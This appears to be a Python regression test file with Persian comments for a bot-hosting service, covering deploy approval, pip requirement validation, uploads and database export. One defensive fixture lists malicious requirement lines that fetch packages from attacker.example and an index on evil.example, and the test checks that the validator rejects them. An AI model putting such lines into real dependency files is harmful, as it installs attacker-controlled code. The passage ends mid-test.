"""
تست‌های رگرسیون اصلاحات V3_hosting_files: استقرار (سقف پلن/درخواست باز، claim اتمیک تأیید/رد، نصب پیش از اجرا،
اعلان پس‌زمینه)، آپدیت (بازیابی processing)، اعتبارسنجی و اجرای امن pip، آپلود هم‌زمان، staging جریان‌ها،
خروجی کامل ربات، zip دیتابیس، ریست دیتابیس، متغیرهای محیطی و parse امن callback.

هیچ پروسه‌ای اجرا نمی‌شود (subprocess.run / start_bot_process جایگزین می‌شوند) و هیچ سرویس واقعی صدا زده نمی‌شود.
اجرا:  python -m unittest tests.test_fix_v3 -v
"""
try:
    from tests import _bootstrap
except ImportError:
    import _bootstrap

import json  # noqa: E402
import shutil  # noqa: E402
import sqlite3  # noqa: E402
import threading  # noqa: E402
import time  # noqa: E402
import unittest  # noqa: E402
import zipfile  # noqa: E402
from contextlib import ExitStack  # noqa: E402
from pathlib import Path  # noqa: E402
from unittest import mock  # noqa: E402

try:
    from tests._fakes import BaleRecorder, cb, doc_msg
except ImportError:
    from _fakes import BaleRecorder, cb, doc_msg

from kodbot.config import paths  # noqa: E402
from kodbot.db import connection, schema  # noqa: E402
from kodbot.db.user_state import get_state, set_state  # noqa: E402
from kodbot.handlers.hosting import bots as bots_h  # noqa: E402
from kodbot.handlers.hosting import database as db_h  # noqa: E402
from kodbot.handlers.hosting import deploy  # noqa: E402
from kodbot.handlers.hosting import update as update_h  # noqa: E402
from kodbot.handlers.hosting import upload  # noqa: E402
from kodbot.handlers.hosting.common import CANCEL_FLOW_CALLBACK  # noqa: E402
from kodbot.handlers.routes import hosting as hosting_routes  # noqa: E402
from kodbot.services.hosting import databases, db_files, env_vars, requirements, staging, updates  # noqa: E402
from kodbot.services.hosting.errors import DeployError  # noqa: E402
from kodbot.services.hosting.locks import bot_op_lock  # noqa: E402
from kodbot.utils import files as files_util  # noqa: E402

ADMIN = 111


def _backup_supported() -> bool:
    """بعضی محیط‌های تحلیل (sandbox) اتصال sqlite را proxy می‌کنند و Connection.backup() کار نمی‌کند."""
    a, b = sqlite3.connect(":memory:"), sqlite3.connect(":memory:")
    try:
        a.backup(b)
        return True
    except TypeError:
        return False
    finally:
        a.close()
        b.close()


BACKUP_SUPPORTED = _backup_supported()


def _copy_snapshot(src, dst):
    Path(dst).parent.mkdir(parents=True, exist_ok=True)
    shutil.copy2(src, dst)
OWNER = 7301
OTHER = 7302


def _sync(fn, *a, **k):
    return fn(*a, **k)


def q(uid, data):
    return cb(uid, data)["callback_query"]


def _rows(sql, args=()):
    with connection.get_db() as conn:
        return [dict(r) for r in conn.execute(sql, args).fetchall()]


class _Base(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        assert paths.DB_PATH.startswith(_bootstrap.TEST_DATA_DIR)
        schema.init_db()

    def setUp(self):
        self.rec = BaleRecorder()
        self.stack = ExitStack()
        self.stack.enter_context(self.rec.patch())
        for mod in (deploy, update_h, bots_h, db_h, requirements):
            self.stack.enter_context(mock.patch.object(mod, "_run_async", _sync))
        self.pip_calls = []
        self.stack.enter_context(mock.patch.object(requirements.subprocess, "run", self._fake_pip))
        self.stack.enter_context(mock.patch.object(requirements, "pip_host_constraint_args", lambda: []))
        with connection.get_db() as conn:
            for uid in (OWNER, OTHER):
                conn.execute("INSERT OR REPLACE INTO users (user_id, full_name, plan, plan_expires_at, extra_bots, "
                             "extra_libraries) VALUES (?, 'Ali_Reza*', 'free', NULL, 0, 5)", (uid,))

    def tearDown(self):
        self.stack.close()
        with connection.get_db() as conn:
            for t in ("deployed_bots", "pending_requests", "library_installs", "user_states", "bot_env_vars"):
                conn.execute(f"DELETE FROM {t}")
        for d in (paths.STAGING_DIR, paths.BOTS_DIR, paths.PENDING_UPDATES_DIR):
            for child in Path(d).iterdir():
                shutil.rmtree(child, ignore_errors=True) if child.is_dir() else child.unlink()

    def _fake_pip(self, args, **kw):
        self.pip_calls.append((list(args), kw))
        return mock.Mock(returncode=0, stdout="", stderr="")

    def _stage_project(self, uid, files, bot_name="MyBot", entry="main.py", state="deploy_confirm"):
        sid, root, project = staging.new_staging_dir(uid)
        for rel, content in files.items():
            p = project / rel
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text(content, encoding="utf-8")
        set_state(uid, state, {"bot_name": bot_name, "entry": entry, "staging_id": sid, "mode": "files"})
        return sid, root

    def _make_bot(self, uid, name="B1", status="running", files=None):
        d = Path(paths.BOTS_DIR) / f"{uid}_{name}"
        d.mkdir(parents=True, exist_ok=True)
        for rel, content in (files or {"main.py": "print(1)\n"}).items():
            (d / rel).write_text(content, encoding="utf-8")
        with connection.get_db() as conn:
            cur = conn.execute("INSERT INTO deployed_bots (user_id, bot_name, file_path, status) VALUES (?,?,?,?)",
                               (uid, name, str(d / "main.py"), status))
            return cur.lastrowid, d

    def _submit(self, uid=OWNER, files=None, bot_name="MyBot"):
        sid, root = self._stage_project(uid, files or {"main.py": "print('hi')\n"}, bot_name=bot_name)
        deploy.handle_deploy_submit(q(uid, "deploy_submit"))
        return sid, root

    def _answers(self):
        return [p.get("text", "") for p in self.rec.payloads("answerCallbackQuery")]


# ─────────────── C-02 / L-02 / M-38 : ثبت درخواست استقرار ───────────────
class DeployRequestTests(_Base):
    def test_pending_request_counts_toward_plan_limit(self):
        """C-02: با پلن رایگان (۱ ربات) درخواست دوم رد می‌شود؛ هیچ پوشه/ردیف/پیامی برای مدیر ساخته نمی‌شود."""
        self._submit()
        self.assertEqual(len(_rows("SELECT * FROM deployed_bots WHERE user_id=?", (OWNER,))), 1)
        docs_before = len(self.rec.payloads("sendDocument"))
        sid2, root2 = self._submit(bot_name="Second")
        bots = _rows("SELECT * FROM deployed_bots WHERE user_id=?", (OWNER,))
        self.assertEqual(len(bots), 1)
        self.assertTrue(any("حداکثر تعداد ربات" in a for a in self._answers()))
        self.assertTrue((root2 / "project" / "main.py").is_file(), "staging نباید به BOTS_DIR منتقل شود")
        self.assertEqual(len(self.rec.payloads("sendDocument")), docs_before)
        # مرحله‌ی deploy_new هم سمت سرور رد می‌کند
        self.rec.calls.clear()
        deploy.handle_deploy_new(q(OWNER, "deploy_new"))
        self.assertTrue(any("محدودیت پلن" in t for t in self.rec.texts()))

    def test_open_request_cap_even_with_bot_quota(self):
        with connection.get_db() as conn:
            conn.execute("UPDATE users SET extra_bots=10 WHERE user_id=?", (OWNER,))
        self._submit(bot_name="A1")
        self._submit(bot_name="A2")
        self._submit(bot_name="A3")
        self.assertEqual(len(_rows("SELECT * FROM pending_requests WHERE user_id=? AND type='deploy'", (OWNER,))),
                         deploy.MAX_PENDING_DEPLOYS_PER_USER)

    def test_submit_feature_and_single_review_file_after_user_reply(self):
        """M-38: ابتدا پاسخ به کاربر، سپس برای هر مدیر یک پیام و دقیقاً یک فایل بررسی (zip پروژه‌ی چندفایلی)."""
        self._submit(files={"main.py": "import helper\n", "helper.py": "x = 1\n", "config.json": "{}"})
        bots = _rows("SELECT * FROM deployed_bots WHERE user_id=?", (OWNER,))
        self.assertEqual(bots[0]["status"], "pending")
        reqs = _rows("SELECT * FROM pending_requests WHERE type='deploy'")
        self.assertEqual(len(reqs), 1)
        self.assertEqual(json.loads(reqs[0]["data"])["bot_id"], bots[0]["id"])
        methods = self.rec.methods()
        self.assertEqual(methods.count("sendDocument"), 1)
        self.assertLess(methods.index("editMessageText"), methods.index("sendDocument"))
        admin_msgs = [p for p in self.rec.payloads("sendMessage") if p.get("chat_id") == ADMIN]
        self.assertTrue(admin_msgs and "Ali\\_Reza\\*" in admin_msgs[0]["text"])
        self.assertIsNone(get_state(OWNER)["state"])

    def test_db_failure_leaves_no_orphan_folder(self):
        """L-02: خطای ثبت → هیچ ردیف pending بی‌درخواست و هیچ پوشه‌ی ماندگار."""
        before = _rows("SELECT * FROM deployed_bots")
        with mock.patch.object(deploy, "build_manifest", lambda *a, **k: [object()]):
            self._submit()
        # مقایسه با وضعیت پیش از تست تا ردیفهای فایلهای تست دیگر (اجرای یکجا در یک پروسه) اثر نگذارند.
        self.assertEqual(_rows("SELECT * FROM deployed_bots"), before)
        self.assertEqual(list(Path(paths.BOTS_DIR).iterdir()), [])
        self.assertTrue(any("ناموفق" in a for a in self._answers()))


# ─────────────── M-10 / M-11 / M-20 / L-34 : تأیید و رد استقرار ───────────────
class DeployApprovalTests(_Base):
    def setUp(self):
        super().setUp()
        self.order = []
        self.stack.enter_context(mock.patch.object(deploy, "install_bot_requirements_sync", self._fake_install))
        self.stack.enter_context(mock.patch.object(deploy, "start_bot_process", self._fake_start))
        self.stack.enter_context(mock.patch.object(deploy, "create_bot_backup", lambda *a, **k: None))
        self.stack.enter_context(mock.patch.object(deploy, "stream_logs", lambda *a, **k: None))
        self.start_result = "/tmp/fake.log"

    def _fake_install(self, *a, **k):
        self.order.append("install")
        return {"installed": ["flask"], "failed": [], "skipped_over_limit": [], "timed_out": [], "rejected": [],
                "host_provided": []}

    def _fake_start(self, *a, **k):
        self.order.append("start")
        return self.start_result

    def _pending(self):
        self._submit()
        return _rows("SELECT * FROM pending_requests WHERE type='deploy'")[0]["id"]

    def test_requirements_installed_before_start(self):
        """M-20: نصب همگام کتابخانه‌ها پیش از اجرا؛ وضعیت running و گزارش نصب."""
        rid = self._pending()
        deploy.handle_admin_approve_deploy(q(ADMIN, f"admin_approve_deploy:{rid}"), rid)
        self.assertEqual(self.order, ["install", "start"])
        bot = _rows("SELECT * FROM deployed_bots")[0]
        self.assertEqual(bot["status"], "running")
        self.assertEqual(bot["approved_by"], ADMIN)
        self.assertEqual(_rows("SELECT status FROM pending_requests WHERE id=?", (rid,))[0]["status"], "approved")
        self.assertTrue(any("flask" in t for t in self.rec.texts(OWNER)))

    def test_double_approve_runs_once(self):
        """M-11: claim اتمیک؛ کلیک دوم/مدیر دوم هیچ پروسه‌ی دومی نمی‌سازد."""
        rid = self._pending()
        with mock.patch.object(deploy, "_run_async", lambda *a, **k: None):
            deploy.handle_admin_approve_deploy(q(ADMIN, f"admin_approve_deploy:{rid}"), rid)
            deploy.handle_admin_approve_deploy(q(ADMIN, f"admin_approve_deploy:{rid}"), rid)
        self.assertEqual(_rows("SELECT status FROM pending_requests WHERE id=?", (rid,))[0]["status"], "processing")
        self.assertTrue(any("قبلاً پردازش شده" in a for a in self._answers()))
        updates.finish_request(rid, "pending")

    def test_approve_deploy_rejects_other_request_type(self):
        bot_id, _d = self._make_bot(OWNER, status="running")
        with connection.get_db() as conn:
            rid = conn.execute("INSERT INTO pending_requests (type, user_id, data) VALUES ('deploy_update', ?, ?)",
                               (OWNER, json.dumps({"bot_id": bot_id}))).lastrowid
        deploy.handle_admin_approve_deploy(q(ADMIN, f"admin_approve_deploy:{rid}"), rid)
        self.assertEqual(self.order, [])
        self.assertEqual(_rows("SELECT status FROM pending_requests WHERE id=?", (rid,))[0]["status"], "pending")

    def test_non_admin_cannot_approve(self):
        rid = self._pending()
        deploy.handle_admin_approve_deploy(q(OTHER, f"admin_approve_deploy:{rid}"), rid)
        self.assertEqual(self.order, [])
        self.assertEqual(_rows("SELECT status FROM pending_requests WHERE id=?", (rid,))[0]["status"], "pending")

    def test_start_failure_marks_error_not_success(self):
        """L-34: start_bot_process=None → وضعیت error و پیام شکست (نه «تایید و اجرا شد»)."""
        self.start_result = None
        rid = self._pending()
        deploy.handle_admin_approve_deploy(q(ADMIN, f"admin_approve_deploy:{rid}"), rid)
        self.assertEqual(_rows("SELECT status FROM deployed_bots")[0]["status"], "error")
        self.assertFalse(any("تایید و اجرا شد" in t for t in self.rec.texts()))

    def test_deleted_bot_request_is_cancelled(self):
        """L-34: ربات pending حذف‌شده → درخواست cancelled، بدون استثنا."""
        rid = self._pending()
        bot_id = _rows("SELECT id FROM deployed_bots")[0]["id"]
        updates.cancel_pending_updates_for_bot(bot_id)
        self.assertEqual(_rows("SELECT status FROM pending_requests WHERE id=?", (rid,))[0]["status"], "cancelled")
        with connection.get_db() as conn:
            conn.execute("UPDATE pending_requests SET status='pending' WHERE id=?", (rid,))
            conn.execute("DELETE FROM deployed_bots WHERE id=?", (bot_id,))
        deploy.handle_admin_approve_deploy(q(ADMIN, f"admin_approve_deploy:{rid}"), rid)
        self.assertEqual(_rows("SELECT status FROM pending_requests WHERE id=?", (rid,))[0]["status"], "cancelled")
        self.assertEqual(self.order, [])

    def test_reject_after_approval_is_refused(self):
        """M-10: رد پس از تأیید ربات در حال اجرا را rejected نمی‌کند."""
        rid = self._pending()
        deploy.handle_admin_reject_deploy(q(ADMIN, f"admin_reject_deploy:{rid}"), rid)
        state = get_state(ADMIN)
        self.assertEqual(state["state"], "reject_deploy_reason")
        deploy.handle_admin_approve_deploy(q(ADMIN, f"admin_approve_deploy:{rid}"), rid)
        self.rec.calls.clear()
        deploy.finish_reject_deploy(ADMIN, state, "late")
        self.assertEqual(_rows("SELECT status FROM deployed_bots")[0]["status"], "running")
        self.assertEqual(_rows("SELECT status FROM pending_requests WHERE id=?", (rid,))[0]["status"], "approved")
        self.assertTrue(any("قبلاً پردازش شده" in t for t in self.rec.texts(ADMIN)))
        self.assertFalse(self.rec.texts(OWNER))

    def test_reject_pending_marks_rejected_cleans_folder_and_escapes_reason(self):
        rid = self._pending()
        bot = _rows("SELECT * FROM deployed_bots")[0]
        folder = Path(bot["file_path"]).parent
        self.assertTrue(folder.is_dir())
        deploy.finish_reject_deploy(ADMIN, {"state": "reject_deploy_reason", "data": {"req_id": rid}}, "bad_code *x*")
        self.assertEqual(_rows("SELECT status FROM deployed_bots")[0]["status"], "rejected")
        self.assertEqual(_rows("SELECT status FROM pending_requests WHERE id=?", (rid,))[0]["status"], "rejected")
        self.assertFalse(folder.exists())
        self.assertTrue(any("bad\\_code \\*x\\*" in t for t in self.rec.texts(OWNER)))
        # تکرار (کلیک دوم) کاری نمی‌کند
        deploy.finish_reject_deploy(ADMIN, {"state": "reject_deploy_reason", "data": {"req_id": rid}}, "again")
        self.assertTrue(any("قبلاً پردازش شده" in t for t in self.rec.texts(ADMIN)))

    def test_admin_router_uses_finish_reject_deploy(self):
        from kodbot.handlers.routes import admin as admin_routes
        rid = self._pending()
        deploy.handle_admin_reject_deploy(q(ADMIN, f"admin_reject_deploy:{rid}"), rid)
        admin_routes._finish_reject(ADMIN, ADMIN, "reject_deploy_reason", "no", deploy.finish_reject_deploy)
        self.assertEqual(_rows("SELECT status FROM pending_requests WHERE id=?", (rid,))[0]["status"], "rejected")
        self.assertIsNone(get_state(ADMIN)["state"])


# ─────────────── M-35 / L-34 : claim و بازیابی processing ───────────────
class RequestClaimTests(_Base):
    def _req(self, status="processing", rtype="deploy_update", data=None):
        with connection.get_db() as conn:
            return conn.execute("INSERT INTO pending_requests (type, user_id, data, status) VALUES (?,?,?,?)",
                                (rtype, OWNER, json.dumps(data or {"bot_id": 1}), status)).lastrowid

    def test_stale_processing_returns_to_pending(self):
        rid = self._req()
        self.assertEqual(updates.recover_stale_processing_requests(), 1)
        self.assertEqual(_rows("SELECT status FROM pending_requests WHERE id=?", (rid,))[0]["status"], "pending")

    def test_active_claim_is_not_recovered_and_second_claim_fails(self):
        rid = self._req(status="pending")
        self.assertTrue(updates.claim_pending_request(rid, "deploy_update"))
        self.assertFalse(updates.claim_pending_request(rid, "deploy_update"))
        self.assertFalse(updates.claim_pending_request(rid, "deploy"))
        self.assertEqual(updates.recover_stale_processing_requests(), 0)
        self.assertTrue(updates.finish_request(rid, "approved"))
        self.assertEqual(_rows("SELECT status FROM pending_requests WHERE id=?", (rid,))[0]["status"], "approved")

    def test_stuck_update_no_longer_blocks_new_updates(self):
        """M-35: processing بی‌صاحب به pending برمی‌گردد و مدیر می‌تواند ردش کند؛ بعد آپدیت جدید آزاد است."""
        bot_id, _d = self._make_bot(OWNER)
        rid = self._req(data={"bot_id": bot_id})
        self.assertIsNotNone(update_h._pending_update_for_bot(bot_id))
        self.assertEqual(_rows("SELECT status FROM pending_requests WHERE id=?", (rid,))[0]["status"], "pending")
        update_h.finish_reject_update(ADMIN, {"data": {"req_id": rid}}, "stale")
        self.assertIsNone(update_h._pending_update_for_bot(bot_id))

    def test_apply_with_missing_files_finishes_failed(self):
        bot_id, _d = self._make_bot(OWNER)
        rid = self._req(status="pending", data={"bot_id": bot_id, "pending_dir": "/nonexistent", "entry": "main.py"})
        update_h.handle_admin_approve_update(q(ADMIN, f"admin_approve_update:{rid}"), rid)
        self.assertEqual(_rows("SELECT status FROM pending_requests WHERE id=?", (rid,))[0]["status"], "failed")

    def test_cancel_covers_processing_and_deploy(self):
        bot_id, _d = self._make_bot(OWNER)
        pdir = Path(paths.PENDING_UPDATES_DIR) / "x_1_2"
        pdir.mkdir(parents=True)
        r1 = self._req(data={"bot_id": bot_id, "pending_dir": str(pdir)})
        r2 = self._req(status="pending", rtype="deploy", data={"bot_id": bot_id})
        self.assertEqual(updates.cancel_pending_updates_for_bot(bot_id), 2)
        self.assertFalse(pdir.exists())
        for rid in (r1, r2):
            self.assertEqual(_rows("SELECT status FROM pending_requests WHERE id=?", (rid,))[0]["status"], "cancelled")

    def test_finish_reject_update_escapes_reason(self):
        rid = self._req(status="pending", data={"bot_id": 1, "bot_name": "a_b"})
        update_h.finish_reject_update(ADMIN, {"data": {"req_id": rid}}, "r_1")
        self.assertEqual(_rows("SELECT status FROM pending_requests WHERE id=?", (rid,))[0]["status"], "rejected")
        self.assertTrue(any("a\\_b" in t and "r\\_1" in t for t in self.rec.texts(OWNER)))


# ─────────────── C-09 / M-25 / M-26 / M-47 / L-47 : وابستگی‌ها ───────────────
class RequirementsTests(_Base):
    def _bot_dir(self, files):
        bot_id, d = self._make_bot(OWNER, files=files)
        return bot_id, str(d / "main.py")

    def test_malicious_requirement_lines_are_rejected_and_pip_env_is_minimal(self):
        """C-09: URL/VCS/مسیر/گزینه رد؛ pip فقط با مشخصه‌ی معتبر، «--» و env بدون اسرار اجرا می‌شود."""
        bot_id, fp = self._bot_dir({"main.py": "print(1)\n", "requirements.txt": (
            "evilpkg @ https://attacker.example/evil-1.0.tar.gz\n"
            "git+https://attacker.example/repo.git\n"
            "./localpkg\n"
            "-r other.txt\n"
            "--index-url https://evil.example/simple\n"
            "x.whl\n"
            "flask>=2.0  # web\n")})
        res = requirements.install_bot_requirements_sync(bot_id, fp, OWNER, 60)
        self.assertEqual(res["installed"], ["flask>=2.0"])
        self.assertEqual(len(res["rejected"]), 6)
        self.assertEqual(len(self.pip_calls), 1)
        args, kw = self.pip_calls[0]
        self.assertEqual(args[-2:], ["--", "flask>=2.0"])
        self.assertIn("env", kw)
        for secret in ("BOT_TOKEN", "ADMIN_IDS", "DATA_DIR", "PAYMENT_TOKEN"):
            self.assertNotIn(secret, kw["env"])
        report = requirements.format_install_report(res)
        self.assertIn("رد شدند", report)

    def test_versions_kept_and_duplicates_install_once(self):
        """L-47 / M-25: نسخه و extras حفظ، تکراری یکتا، ثبت library_installs فقط یک بار."""
        bot_id, fp = self._bot_dir({"main.py": "print(1)\n", "requirements.txt":
                                    "foo~=1.0 # c\nFoo==2\nbar[extra] >= 1, <3\n"})
        specs, rejected = requirements.collect_bot_requirements_detailed(bot_id, fp)
        self.assertEqual(specs, ["foo~=1.0", "bar[extra]>=1,<3"])
        self.assertEqual(rejected, [])
        requirements.install_bot_requirements_sync(bot_id, fp, OWNER, 60)
        requirements.install_bot_requirements_sync(bot_id, fp, OWNER, 60)
        names = sorted(r["library_name"] for r in _rows("SELECT library_name FROM library_installs WHERE user_id=?",
                                                         (OWNER,)))
        self.assertEqual(names, ["bar", "foo"])

    def test_import_scan_maps_to_distribution(self):
        """M-26: import PIL / yaml → Pillow / PyYAML؛ stdlib و ماژول محلی نصب نمی‌شوند."""
        bot_id, fp = self._bot_dir({"main.py": "import PIL\nimport yaml\nimport os\nimport helper\n",
                                    "helper.py": "x = 1\n"})
        self.assertEqual(requirements.collect_bot_requirements(bot_id, fp), ["Pillow", "PyYAML"])

    def test_host_dependencies_are_not_reinstalled_or_recorded(self):
        """M-47: requests (وابستگی خود کدبات) به نام کاربر نصب/ثبت نمی‌شود."""
        bot_id, fp = self._bot_dir({"main.py": "print(1)\n", "requirements.txt": "requests==1.0\nflask\n"})
        res = requirements.install_bot_requirements_sync(bot_id, fp, OWNER, 60)
        self.assertEqual(res["host_provided"], ["requests"])
        self.assertEqual([c[0][-1] for c in self.pip_calls], ["flask"])
        self.assertEqual([r["library_name"] for r in _rows("SELECT library_name FROM library_installs")], ["flask"])

    def test_auto_install_wrapper_uses_sync_path(self):
        bot_id, fp = self._bot_dir({"main.py": "print(1)\n", "requirements.txt": "flask\nflask\n"})
        requirements.auto_install_bot_requirements(bot_id, fp, OWNER)
        self.assertEqual(len(self.pip_calls), 1)
        self.assertTrue(any("نصب خودکار" in t for t in self.rec.texts(OWNER)))

    def test_archive_names_rejected(self):
        for bad in ("x.whl", "pkg.tar.gz", "a.zip==1"):
            self.assertIsNone(requirements.validate_requirement_spec(bad)[0], bad)
        self.assertEqual(requirements.validate_requirement_spec("zipp==3.0")[0], "zipp==3.0")


# ─────────────── M-12 / M-32 / L-13 : آپلود و جریان‌ها ───────────────
class UploadFlowTests(_Base):
    def test_concurrent_uploads_of_same_user_are_serialized(self):
        """M-12: پردازش دو فایل هم‌زمان یک کاربر روی هم نمی‌افتد."""
        active, overlaps = [], []

        def fake_locked(message, kind):
            if active:
                overlaps.append(1)
            active.append(1)
            time.sleep(0.05)
            active.pop()

        with mock.patch.object(upload, "_handle_project_upload_locked", fake_locked):
            ts = [threading.Thread(target=upload._handle_project_upload, args=(doc_msg(OWNER)["message"], "new"))
                  for _ in range(3)]
            for t in ts:
                t.start()
            for t in ts:
                t.join(5)
        self.assertEqual(overlaps, [])

    def test_new_flow_cleans_previous_staging(self):
        """M-32: شروع استقرار جدید staging جریان قبلی (جایگزینی دیتابیس) را پاک می‌کند."""
        sid, root, _p = staging.new_staging_dir(OWNER)
        set_state(OWNER, "bot_db_confirm_apply", {"bot_id": 1, "staging_id": sid, "items": []})
        deploy.handle_deploy_new(q(OWNER, "deploy_new"))
        self.assertFalse(root.exists())
        self.assertEqual(get_state(OWNER)["state"], "deploy_waiting_name")
        markup = self.rec.payloads("editMessageText")[-1]["reply_markup"]
        self.assertIn(CANCEL_FLOW_CALLBACK, json.dumps(markup))

    def test_update_zip_validated_with_owner_and_flags_kept_after_expiry(self):
        """L-13: آپدیت مدیر برای ربات صاحب: اعتبارسنجی با owner_id و حفظ owner_id/admin_direct."""
        bot_id, _d = self._make_bot(OWNER)
        set_state(ADMIN, "bot_update_wait_file", {"bot_id": bot_id, "owner_id": OWNER, "admin_direct": True,
                                                   "staging_id": "expired_1_1", "mode": "files"})
        seen = {}

        def fake_dl(file_id, dest, max_bytes, timeout=120.0):
            with zipfile.ZipFile(dest, "w") as zf:
                zf.writestr("main.py", "print(1)\n")
            return {"ok": True, "size": 10, "error": ""}

        def fake_prepare(zip_path, project, uid):
            seen["uid"] = uid
            (Path(project) / "main.py").write_text("print(1)\n", encoding="utf-8")
            return {"ok": True, "candidates": ["main.py"], "entry": "main.py", "error": ""}

        with mock.patch.object(upload, "download_bale_file", fake_dl), \
                mock.patch.object(upload, "prepare_project_from_zip", fake_prepare):
            upload._handle_project_upload(doc_msg(ADMIN, file_name="p.zip")["message"], "update")
        self.assertEqual(seen["uid"], OWNER)
        data = get_state(ADMIN)["data"]
        self.assertEqual((data.get("owner_id"), data.get("admin_direct")), (OWNER, True))
        self.assertTrue(any("اعمال آپدیت" in json.dumps(p.get("reply_markup"), ensure_ascii=False)
                            for p in self.rec.payloads("sendMessage")))

    def test_upload_after_flow_cancelled_is_ignored(self):
        set_state(OWNER, "main", {})
        upload._handle_project_upload(doc_msg(OWNER)["message"], "new")
        self.assertEqual([c for c in Path(paths.STAGING_DIR).iterdir()], [])

    def test_staging_per_user_cap(self):
        for _ in range(staging.MAX_STAGING_PER_USER + 2):
            staging.new_staging_dir(OWNER)
        mine = [c for c in Path(paths.STAGING_DIR).iterdir() if c.name.startswith(f"{OWNER}_")]
        self.assertLessEqual(len(mine), staging.MAX_STAGING_PER_USER)

    def test_staging_download_wrapper_is_token_free(self):
        from kodbot.bale.client import BaleDownloadError
        with mock.patch.object(staging, "_bale_download", side_effect=BaleDownloadError("too_big", "حجم زیاد")):
            res = staging.download_bale_file("F", Path(paths.STAGING_DIR) / "x" / "f", 10)
        self.assertFalse(res["ok"])
        self.assertNotIn("TEST_TOKEN", res["error"])


# ─────────────── M-37 : خروجی کامل ربات ───────────────
class FullExportTests(_Base):
    def setUp(self):
        super().setUp()
        if not BACKUP_SUPPORTED:
            self.stack.enter_context(mock.patch.object(db_files, "_sqlite_snapshot", _copy_snapshot))

    def _bot_with_db(self):
        bot_id, d = self._make_bot(OWNER, files={"main.py": "print(1)\n"})
        conn = sqlite3.connect(str(d / "data.db"))
        conn.execute("CREATE TABLE t (x)")
        conn.execute("INSERT INTO t VALUES (42)")
        conn.commit()
        conn.close()
        return bot_id

    def test_export_contains_code_and_consistent_db_snapshot(self):
        bot_id = self._bot_with_db()
        captured = {}

        def fake_send(chat_id, path, caption="", timeout=180):
            with zipfile.ZipFile(path) as zf:
                captured["names"] = sorted(zf.namelist())
                captured["db"] = zf.read("code/data.db")
            return {"ok": True}

        with mock.patch.object(bots_h, "_send_document_big", fake_send):
            bots_h.handle_bot_full_export(q(OWNER, f"bot_full_export:{bot_id}"), bot_id)
        self.assertIn("code/main.py", captured["names"])
        self.assertIn("bot_info.json", captured["names"])
        self.assertTrue(captured["db"].startswith(b"SQLite format 3\x00"))
        self.assertEqual(list(Path(paths.TMP_EXPORT_DIR).glob("tmp*")), [])

    def test_export_reports_size_limit_and_busy(self):
        bot_id = self._bot_with_db()
        with mock.patch.object(bots_h, "BALE_UPLOAD_LIMIT_MB", 0):
            bots_h.handle_bot_full_export(q(OWNER, f"bot_full_export:{bot_id}"), bot_id)
        self.assertTrue(any("بیش از حد" in t for t in self.rec.texts(OWNER)))
        with bot_op_lock(bot_id):
            bots_h.handle_bot_full_export(q(OWNER, f"bot_full_export:{bot_id}"), bot_id)
        self.assertEqual(len(self.rec.payloads("sendDocument")), 0)

    def test_export_denied_for_other_user(self):
        bot_id = self._bot_with_db()
        bots_h.handle_bot_full_export(q(OTHER, f"bot_full_export:{bot_id}"), bot_id)
        self.assertEqual(self.rec.payloads("sendDocument"), [])
        self.assertTrue(any("یافت نشد" in a for a in self._answers()))


# ─────────────── M-43 / L-33 / L-43 / L-29 / L-21 / L-03 / H-14 : دیتابیس ───────────────
class DatabaseFileTests(_Base):
    def _db_zip(self, path):
        raw = Path(path).with_suffix(".raw.db")
        c = sqlite3.connect(str(raw))
        c.execute("CREATE TABLE t (x)")
        c.executemany("INSERT INTO t VALUES (?)", [("y" * 200,)] * 50)
        c.commit()
        c.close()
        with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as zf:
            zf.write(raw, "data.db")
        return path

    def test_corrupt_zip_member_becomes_deploy_error(self):
        """M-43: CRC/فشرده‌سازی خراب → DeployError (نه استثنای بی‌پاسخ)."""
        tmp = Path(paths.STAGING_DIR) / "z"
        tmp.mkdir()
        good = self._db_zip(tmp / "a.zip")
        data = bytearray(good.read_bytes())
        start = data.find(b"data.db") + len(b"data.db") + 20
        for i in range(start, start + 40):
            data[i] ^= 0xFF
        bad = tmp / "bad.zip"
        bad.write_bytes(bytes(data))
        with self.assertRaises(DeployError):
            databases.extract_db_files_from_zip(bad, tmp / "out")
        (tmp / "junk.zip").write_bytes(b"not a zip")
        with self.assertRaises(DeployError):
            databases.extract_db_files_from_zip(tmp / "junk.zip", tmp / "out2")
        items = databases.extract_db_files_from_zip(good, tmp / "out3")
        self.assertEqual([n for n, _p in items], ["data.db"])

    def test_handler_answers_on_corrupt_zip(self):
        """L-33: کاربر پیام خطا می‌گیرد."""
        bot_id, _d = self._make_bot(OWNER)
        set_state(OWNER, "bot_db_wait_file", {"bot_id": bot_id, "op": "upload"})

        def fake_dl(file_id, dest, max_bytes, timeout=120.0):
            Path(dest).parent.mkdir(parents=True, exist_ok=True)
            Path(dest).write_bytes(b"PK\x03\x04garbage")
            return {"ok": True, "size": 10, "error": ""}

        with mock.patch.object(db_h, "download_bale_file", fake_dl):
            db_h.handle_bot_db_file(doc_msg(OWNER, file_name="x.zip")["message"])
        self.assertTrue(any("zip" in t for t in self.rec.texts(OWNER)))

    def test_pick_token_validation(self):
        """L-43: «a» فقط با allow_all و نه برای replace؛ اندیس منفی/خارج رد."""
        bot_id, _d = self._make_bot(OWNER)
        set_state(OWNER, "bot_db_pick", {"bot_id": bot_id, "op": "replace", "files": ["a.db", "b.db"],
                                         "allow_all": False})
        for tok in ("a", "-1", "5", "x"):
            db_h.handle_bot_db_pick(q(OWNER, f"bot_db_pick:{bot_id}:{tok}"), bot_id, tok)
        self.assertEqual(get_state(OWNER)["state"], "bot_db_pick")
        self.assertEqual(sum("نامعتبر" in a for a in self._answers()), 4)
        db_h.handle_bot_db_pick(q(OWNER, f"bot_db_pick:{bot_id}:1"), bot_id, "1")
        st = get_state(OWNER)
        self.assertEqual((st["state"], st["data"]["target_rel"]), ("bot_db_wait_file", "b.db"))

    def test_table_count_limited(self):
        bot_id, d = self._make_bot(OWNER)
        for n in ("a", "b", "c"):
            c = sqlite3.connect(str(d / f"{n}.db"))
            c.execute("CREATE TABLE t (x)")
            c.close()
        out = databases.list_bot_db_files(bot_id, 1)
        self.assertEqual(len(out), 3)
        self.assertEqual([o["tables"] for o in out], [1, None, None])

    def test_reset_clears_tables_with_triggers(self):
        """L-21: تریگر AFTER DELETE جدول خالی‌شده را دوباره پر نمی‌کند و بعد از ریست باقی می‌ماند."""
        p = Path(paths.STAGING_DIR) / "r.db"
        c = sqlite3.connect(str(p))
